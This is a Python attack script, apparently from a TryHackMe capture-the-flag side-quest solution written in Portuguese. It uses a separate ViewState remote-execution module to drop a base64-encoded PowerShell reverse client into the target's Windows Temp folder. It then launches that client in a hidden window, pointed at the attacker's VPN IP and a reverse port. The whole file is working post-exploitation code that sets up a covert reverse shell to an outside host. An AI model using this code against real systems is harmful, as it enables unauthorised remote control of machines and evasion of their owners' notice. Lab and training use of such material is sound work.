#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Inicia um cliente de relay temporário no stream-web da SQ10."""

import argparse
import base64
import ipaddress
from pathlib import Path
import uuid

import fase03_01_sq10_viewstate_exec as remote


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--kali-vpn-ip", required=True)
    parser.add_argument("--gateway-ip", required=True)
    parser.add_argument("--reverse-port", type=int, default=45679)
    args = parser.parse_args()
    ipaddress.ip_address(args.kali_vpn_ip)
    ipaddress.ip_address(args.gateway_ip)
    if not 1 <= args.reverse_port <= 65535:
        parser.error("reverse-port fora do intervalo TCP")

    source = Path(__file__).with_name("fase05_02_sq10_reverse_client.ps1")
    payload = base64.b64encode(source.read_bytes()).decode("ascii")
    remote_path = rf"C:\Windows\Temp\sq10_relay_{uuid.uuid4().hex[:10]}.ps1"
    write = (
        f"[IO.File]::WriteAllBytes('{remote_path}',"
        f"[Convert]::FromBase64String('{payload}'));"
        f"(Get-Item '{remote_path}').Length"
    )
    if remote.main(write):
        raise SystemExit("Falha ao gravar o cliente no laboratório")
    launch = (
        "$p=Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden "
        "-PassThru -ArgumentList @('-NoProfile','-NonInteractive','-File',"
        f"'{remote_path}','-KaliVpnIp','{args.kali_vpn_ip}',"
        f"'-GatewayIp','{args.gateway_ip}','-ReversePort','{args.reverse_port}');"
        "$p.Id"
    )
    if remote.main(launch):
        raise SystemExit("Falha ao iniciar o cliente no laboratório")
    print("Script remoto para remoção ao final:", remote_path)


if __name__ == "__main__":
    main()
